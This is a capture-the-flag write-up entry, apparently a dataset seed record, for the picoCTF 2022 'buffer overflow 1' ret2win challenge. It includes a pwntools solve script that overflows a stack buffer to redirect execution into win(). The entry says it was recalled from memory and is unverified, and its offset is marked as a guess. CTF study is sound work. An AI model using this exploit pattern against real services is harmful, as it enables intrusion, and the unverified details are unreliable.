---
challenge: "buffer overflow 1"
ctf: "picoCTF 2022"
year: 2022
category: pwn
difficulty: easy
points: 200
techniques: [stack-buffer-overflow, ret2win]
tools: [gdb, pwntools, objdump]
tags: [binary-exploitation, stack, ret2win]
source_url: "https://play.picoctf.org/practice"
license: "unknown"
scrape_date: "2026-12-09"
has_runnable_env: true
flag_format: "picoCTF{...}"
verified: false
status: seed
train_ok: true
---

> [!warning] Unverified (hand-converted from recall)
> Recalled from memory to seed the schema, not re-checked against the source. The flag, exact points, year, source URL, and license may be wrong. Verify before relying on this entry.

## Challenge description

A 32-bit C binary with a `vuln()` that overflows a stack buffer, and an unused
`win()` function that reads and prints `flag.txt`.

## Recon

`objdump`/decompiler shows `win`'s address and a buffer read with no bound.
Classic redirect-to-win.

## Key idea

Overwrite the saved return address with `win`'s address so `vuln` returns into
it. See [[ret2win]].

## Solution steps

1. Find the offset from the buffer to the saved return address (cyclic pattern).
2. Find `&win` (`objdump -d` / `elf.symbols['win']`).
3. Payload: `padding + p32(win)`.

## Solve script

```python
from pwn import *
elf = ELF("./vuln")
off = 44                     # (guess: find with a cyclic pattern)
payload = b"A"*off + p32(elf.symbols["win"])
io = remote("HOST", 1234)
io.sendline(payload)
print(io.recvall().decode())
```

## Flag

```
picoCTF{...}   # (unverified)
```

## Source

- Source: picoCTF practice
